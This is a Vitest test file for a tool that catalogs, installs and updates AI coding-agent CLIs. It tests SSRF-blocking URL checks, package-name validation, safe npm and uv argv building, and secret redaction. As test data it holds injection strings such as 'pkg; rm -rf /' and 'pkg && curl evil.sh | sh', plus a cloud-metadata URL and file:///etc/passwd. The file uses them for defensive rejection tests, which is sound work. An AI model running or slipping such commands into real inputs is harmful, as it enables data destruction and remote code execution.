import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { afterEach, describe, expect, it } from "vitest";
import {
  buildProviderCatalog,
  buildSafePackageCommand,
  checkProviderUpdates,
  compareVersions,
  executeProviderPackageAction,
  extractBasePackageName,
  getBundledAcpRegistryEntries,
  isNewerVersion,
  isSafeRegistryUrl,
  loadAcpRegistry,
  parseVersionString,
} from "../src/index.js";

const dirs: string[] = [];
function makeTmpDir(): string {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "pf-catalog-"));
  dirs.push(dir);
  return dir;
}

afterEach(() => {
  for (const d of dirs.splice(0)) {
    fs.rmSync(d, { recursive: true, force: true });
  }
});

describe("ACP Registry URL safety & offline snapshot", () => {
  it("loads all 46 bundled ACP registry agents offline", () => {
    const entries = getBundledAcpRegistryEntries();
    expect(entries.length).toBeGreaterThanOrEqual(46);
    expect(entries.some((e) => e.id === "gemini")).toBe(true);
    expect(entries.some((e) => e.id === "auggie")).toBe(true);
    expect(entries.some((e) => e.id === "amp-acp")).toBe(true);
    for (const e of entries) {
      if (e.icon) expect(e.icon.startsWith("https://")).toBe(true);
      if (e.website) expect(e.website.startsWith("https://")).toBe(true);
      if (e.repository) expect(e.repository.startsWith("https://")).toBe(true);
    }
  });

  it("blocks non-HTTPS and SSRF targets in isSafeRegistryUrl", () => {
    expect(
      isSafeRegistryUrl("https://cdn.agentclientprotocol.com/registry/v1/latest/registry.json"),
    ).toBe(true);
    expect(isSafeRegistryUrl("https://registry.npmjs.org/%40openai%2Fcodex/latest")).toBe(true);

    const blocked = [
      "http://cdn.agentclientprotocol.com/registry.json",
      "https://localhost/registry.json",
      "https://127.0.0.1/registry.json",
      "https://10.0.0.1/registry.json",
      "https://169.254.169.254/latest/meta-data/",
      "https://172.16.0.5/registry.json",
      "https://192.168.1.10/registry.json",
      "https://[::1]/registry.json",
      "https://[fe80::1]/registry.json",
      "https://user:pass@example.com/registry.json",
      "https://printer.local/registry.json",
      "https://meta.internal/registry.json",
      "file:///etc/passwd",
      "javascript:alert(1)",
    ];
    for (const url of blocked) {
      expect(isSafeRegistryUrl(url)).toBe(false);
    }
  });

  it("refuses to call fetcher on unsafe registry URLs", async () => {
    let called = false;
    const res = await loadAcpRegistry({
      url: "http://127.0.0.1:9999/registry.json",
      fetcher: async () => {
        called = true;
        return { ok: true, json: async () => ({ agents: [] }) };
      },
    });
    expect(called).toBe(false);
    expect(res.length).toBeGreaterThan(0);
  });
});

describe("package validation, fixed argv, and semver compare", () => {
  it("extracts safe unversioned package names and rejects injection attempts", () => {
    expect(extractBasePackageName("@anthropic-ai/claude-code@2.1.0", "npx")).toBe(
      "@anthropic-ai/claude-code",
    );
    expect(extractBasePackageName("opencode-ai@latest", "npm")).toBe("opencode-ai");
    expect(extractBasePackageName("kimi-cli==0.9.0", "uvx")).toBe("kimi-cli");

    expect(extractBasePackageName("pkg; rm -rf /", "npm")).toBeUndefined();
    expect(extractBasePackageName("pkg && curl evil.sh | sh", "npx")).toBeUndefined();
    expect(extractBasePackageName("--global-flag", "npm")).toBeUndefined();
    expect(extractBasePackageName("../escape", "npm")).toBeUndefined();
    expect(extractBasePackageName("$(id)", "uvx")).toBeUndefined();
  });

  it("builds strict fixed argv commands for automatable specs only", () => {
    const npmCmd = buildSafePackageCommand(
      {
        kind: "npm",
        package: "@openai/codex",
        automatable: true,
        displayCommand: "npm install -g @openai/codex@latest",
      },
      "update",
    );
    expect(npmCmd).toEqual({
      command: "npm",
      args: ["install", "-g", "--no-audit", "--no-fund", "--", "@openai/codex@latest"],
      displayCommand: "npm install -g @openai/codex@latest",
    });

    const uvCmd = buildSafePackageCommand(
      {
        kind: "uvx",
        package: "kimi-cli",
        automatable: true,
        displayCommand: "uv tool install kimi-cli",
      },
      "install",
    );
    expect(uvCmd?.command).toBe("uv");
    expect(uvCmd?.args).toEqual(["tool", "install", "--", "kimi-cli"]);

    expect(
      buildSafePackageCommand(
        {
          kind: "npm",
          package: "@bad/pkg;id",
          automatable: true,
          displayCommand: "unsafe",
        },
        "install",
      ),
    ).toBeUndefined();

    expect(
      buildSafePackageCommand(
        {
          kind: "manual",
          automatable: false,
          displayCommand: "download manually",
        },
        "install",
      ),
    ).toBeUndefined();
  });

  it("parses and compares semver strings accurately", () => {
    expect(parseVersionString("codex-cli v0.180.0 (abc123)")?.normalized).toBe("0.180.0");
    expect(compareVersions("1.2.3", "1.2.2")).toBe(1);
    expect(compareVersions("1.2.0-alpha.1", "1.2.0")).toBe(-1);
    expect(compareVersions("v2.0.0", "2.0.0")).toBe(0);
    expect(isNewerVersion("0.18.0", "0.18.4")).toBe(true);
    expect(isNewerVersion("2.1.4", "2.1.4")).toBe(false);
    expect(isNewerVersion("2.2.0", "2.1.9")).toBe(false);
  });
});

describe("unified catalog, update checker cache, and safe executor", () => {
  it("deduplicates colliding ACP ids and generates copyable agent prompts", () => {
    const catalog = buildProviderCatalog({
      installedById: {
        codex: { installed: true, version: "0.18.0", enabled: true },
      },
      updatesById: {
        codex: { latestVersion: "0.18.4" },
      },
      extensionProviders: [
        { id: "custom-runner", displayName: "Custom Runner", extensionId: "my-ext" },
      ],
    });
    const codex = catalog.find((e) => e.id === "codex");
    expect(codex?.updateAvailable).toBe(true);
    expect(codex?.agentPrompt).toContain("Install Codex for Pitchfork and verify it with fk setup");
    expect(catalog.some((e) => e.id === "acp-opencode")).toBe(true);
    expect(catalog.filter((e) => e.id === "opencode").length).toBe(1);
    expect(catalog.find((e) => e.id === "custom-runner")?.kind).toBe("extension");
  });

  it("caches upstream npm version checks and respects TTL", async () => {
    const dir = makeTmpDir();
    const cachePath = path.join(dir, "provider-updates.json");
    let fetchCount = 0;
    const fetcher = async () => {
      fetchCount++;
      return {
        ok: true,
        text: async () => JSON.stringify({ version: "0.180.0" }),
      };
    };
    const entries = buildProviderCatalog({
      installedById: {
        codex: { installed: true, version: "0.175.0", enabled: true },
      },
    });

    const first = await checkProviderUpdates({ entries, cachePath, fetcher, ttlMs: 60_000 });
    expect(first.updateCount).toBe(1);
    expect(first.updates[0]?.providerId).toBe("codex");
    expect(first.updates[0]?.latestVersion).toBe("0.180.0");
    expect(fetchCount).toBe(1);

    const second = await checkProviderUpdates({ entries, cachePath, fetcher, ttlMs: 60_000 });
    expect(second.fromCache).toBe(true);
    expect(second.updateCount).toBe(1);
    expect(fetchCount).toBe(1);
  });

  it("executes allowlisted install/update via runner and refuses manual ones safely", async () => {
    const catalog = buildProviderCatalog();
    const codex = catalog.find((e) => e.id === "codex")!;
    const antigravity = catalog.find((e) => e.id === "antigravity")!;

    let capturedCmd: { command: string; args: readonly string[] } | null = null;
    const okRes = await executeProviderPackageAction(codex, "update", {
      previousVersion: "0.175.0",
      runner: async (command, args) => {
        capturedCmd = { command, args };
        return { ok: true, stdout: "updated", stderr: "" };
      },
      probeAfter: async () => "0.180.0",
    });
    expect(okRes.ok).toBe(true);
    expect(okRes.currentVersion).toBe("0.180.0");
    expect(capturedCmd).toEqual({
      command: "npm",
      args: ["install", "-g", "--no-audit", "--no-fund", "--", "@openai/codex@latest"],
    });

    const manualRes = await executeProviderPackageAction(antigravity, "install", {
      runner: async () => {
        throw new Error("should never spawn for manual install");
      },
    });
    expect(manualRes.ok).toBe(false);
    expect(manualRes.manualRequired).toBe(true);
    expect(manualRes.agentPrompt).toContain("Install Antigravity for Pitchfork");
  });
});

describe("R1 security & contract regressions", () => {
  it("validates EVERY bundled ACP snapshot entry (npx, uvx, and all binary distributions)", async () => {
    const { isSafeBinaryDistribution, isSafePackageName, isSafeRegistryCommand } = await import(
      "../src/index.js"
    );
    const entries = getBundledAcpRegistryEntries();
    expect(entries.length).toBe(46);
    let validatedCount = 0;
    let binaryCount = 0;
    for (const entry of entries) {
      const dist = entry.distribution;
      expect(dist, entry.id).toBeDefined();
      if (dist!.kind === "npx" || dist!.kind === "uvx") {
        expect(isSafePackageName(dist!.package ?? "", dist!.kind), entry.id).toBe(true);
        expect(isSafeRegistryCommand(entry), entry.id).toBe(true);
        validatedCount++;
      } else if (dist!.kind === "binary") {
        expect(isSafeBinaryDistribution(entry), entry.id).toBe(true);
        binaryCount++;
        validatedCount++;
      }
    }
    expect(binaryCount).toBeGreaterThan(0);
    expect(validatedCount).toBe(entries.length);

    // Reject unsafe binary archive/cmd/sha256 descriptors.
    expect(
      isSafeBinaryDistribution({
        id: "bad-bin",
        name: "Bad Bin",
        command: { command: "bad", args: [] },
        distribution: {
          kind: "binary",
          cmd: "../evil",
          archive: "http://example.com/a.tar.gz",
          args: [],
        },
        source: "registry",
      }),
    ).toBe(false);
  });

  it("blocks trailing-dot localhost, CGNAT, IPv4-mapped IPv6, DNS rebinding, and unsafe redirects", async () => {
    const { assertSafePublicRegistryUrl, fetchHttpsWithSafeRedirects, isPublicIpAddress } =
      await import("../src/index.js");

    expect(isSafeRegistryUrl("https://localhost./registry.json")).toBe(false);
    expect(isSafeRegistryUrl("https://foo.localhost./registry.json")).toBe(false);
    expect(isSafeRegistryUrl("https://100.64.0.1/registry.json")).toBe(false);
    expect(isSafeRegistryUrl("https://[::ffff:127.0.0.1]/registry.json")).toBe(false);
    expect(isSafeRegistryUrl("https://[::ffff:7f00:1]/registry.json")).toBe(false);
    expect(isPublicIpAddress("100.64.0.1")).toBe(false);
    expect(isPublicIpAddress("::ffff:127.0.0.1")).toBe(false);
    expect(isPublicIpAddress("::ffff:7f00:1")).toBe(false);
    expect(isPublicIpAddress("::ffff:0a00:0001")).toBe(false);
    expect(isPublicIpAddress("0:0:0:0:0:0:0:1")).toBe(false);
    expect(isPublicIpAddress("0000:0000:0000:0000:0000:0000:0000:0001")).toBe(false);
    expect(isPublicIpAddress("0:0:0:0:0:0:0:0")).toBe(false);
    expect(isPublicIpAddress("2001:db8::1")).toBe(false);
    expect(isPublicIpAddress("fc00::1")).toBe(false);
    expect(isPublicIpAddress("fe80::1")).toBe(false);
    expect(isPublicIpAddress("2606:4700:4700::1111")).toBe(true);
    expect(isPublicIpAddress("1.1.1.1")).toBe(true);

    // DNS rebinding check
    await expect(
      assertSafePublicRegistryUrl("https://rebind.example/registry.json", {
        dnsLookup: async () => [{ address: "127.0.0.1", family: 4 }],
      }),
    ).rejects.toThrow(/non-public/);

    // Redirect to non-HTTPS or loopback rejected
    await expect(
      fetchHttpsWithSafeRedirects("https://example.com/start", {
        dnsLookup: async () => [{ address: "93.184.216.34", family: 4 }],
        fetcher: async () => ({
          ok: false,
          status: 302,
          headers: {
            get: (k: string) => (k.toLowerCase() === "location" ? "http://127.0.0.1/x" : null),
          },
        }),
      }),
    ).rejects.toThrow(/unsafe URL/i);
  });

  it("streams upstream metadata and aborts when exceeding byte limit without Content-Length", async () => {
    const { fetchLatestNpmVersion } = await import("../src/index.js");
    let cancelled = false;
    const stream = new ReadableStream<Uint8Array>({
      pull(ctrl) {
        ctrl.enqueue(new Uint8Array(1024).fill(65));
      },
      cancel() {
        cancelled = true;
      },
    });
    await expect(
      fetchLatestNpmVersion("@openai/codex", {
        maxBytes: 2048,
        fetcher: async () => ({
          ok: true,
          status: 200,
          headers: { get: () => null },
          body: stream,
        }),
      }),
    ).rejects.toThrow(/exceeded 2048 bytes/);
    expect(cancelled).toBe(true);
  });

  it("rejects leading-hyphen npm names and places -- before package operands", () => {
    expect(extractBasePackageName("-test", "npm")).toBeUndefined();
    expect(extractBasePackageName(".hidden", "npm")).toBeUndefined();
    expect(extractBasePackageName("_priv", "npm")).toBeUndefined();
    expect(extractBasePackageName("@-bad/pkg", "npx")).toBeUndefined();

    expect(
      buildSafePackageCommand(
        {
          kind: "npm",
          package: "-test",
          automatable: true,
          displayCommand: "unsafe",
        },
        "install",
      ),
    ).toBeUndefined();

    const npmCmd = buildSafePackageCommand(
      {
        kind: "npm",
        package: "@openai/codex",
        automatable: true,
        displayCommand: "npm install -g @openai/codex@latest",
      },
      "update",
    );
    expect(npmCmd?.args).toEqual([
      "install",
      "-g",
      "--no-audit",
      "--no-fund",
      "--",
      "@openai/codex@latest",
    ]);

    const uvCmd = buildSafePackageCommand(
      {
        kind: "uvx",
        package: "kimi-cli",
        automatable: true,
        displayCommand: "uv tool install kimi-cli",
      },
      "update",
    );
    expect(uvCmd?.args).toEqual(["tool", "upgrade", "--", "kimi-cli"]);
  });

  it("filters secrets from installer env, redacts command output, and refuses generic runner probes", async () => {
    const { buildSafeInstallerEnv, probeCliVersion, redactSensitiveOutput } = await import(
      "../src/index.js"
    );

    const safeEnv = buildSafeInstallerEnv({
      PATH: "/usr/bin",
      HOME: "/home/u",
      XDG_CACHE_HOME: "/home/u/.cache",
      npm_config_registry: "https://registry.npmjs.org",
      npm_config_authToken: "secret-npm-tok",
      OPENAI_API_KEY: "sk-secret1234567890",
      PITCHFORK_API_TOKEN: "pf-secret",
    });
    expect(safeEnv["PATH"]).toBe("/usr/bin");
    expect(safeEnv["npm_config_registry"]).toBe("https://registry.npmjs.org");
    expect(safeEnv["OPENAI_API_KEY"]).toBeUndefined();
    expect(safeEnv["PITCHFORK_API_TOKEN"]).toBeUndefined();
    expect(safeEnv["npm_config_authToken"]).toBeUndefined();

    const scrubbed = redactSensitiveOutput(
      'Authorization: Bearer abcdef123456 token=xyz999 {"token":"dummycredential","apiKey":"keysecret1","refresh_token":"refsecret2"} https://user:pass@example.com sk-1234567890abcdef',
    );
    expect(scrubbed).not.toContain("abcdef123456");
    expect(scrubbed).not.toContain("xyz999");
    expect(scrubbed).not.toContain("dummycredential");
    expect(scrubbed).not.toContain("keysecret1");
    expect(scrubbed).not.toContain("refsecret2");
    expect(scrubbed).not.toContain("user:pass");
    expect(scrubbed).not.toContain("sk-1234567890abcdef");

    let probed = false;
    const probeRunner = async () => {
      probed = true;
      return { ok: true, stdout: "10.0.0", stderr: "" };
    };
    expect(await probeCliVersion("/usr/bin/npx", ["--version"], probeRunner)).toBeUndefined();
    expect(
      await probeCliVersion("/usr/bin/unlisted-custom-bin", ["--version"], probeRunner),
    ).toBeUndefined();
    expect(probed).toBe(false);

    // ACP health() must not probe generic runners (npx/uvx) as agent binaries.
    const { AcpProviderAdapter } = await import("../src/index.js");
    let healthProbed = false;
    const npxAdapter = new AcpProviderAdapter({
      id: "auggie",
      command: { command: "npx", args: ["-y", "@augmentcode/auggie@1.3.1", "--acp"] },
      runCli: async () => {
        healthProbed = true;
        return { ok: true, stdout: "10.9.0", stderr: "" };
      },
    });
    const health = await npxAdapter.health();
    expect(healthProbed).toBe(false);
    expect(health.version).toBeUndefined();
    expect(health.status).toBe("unavailable");
  });
});
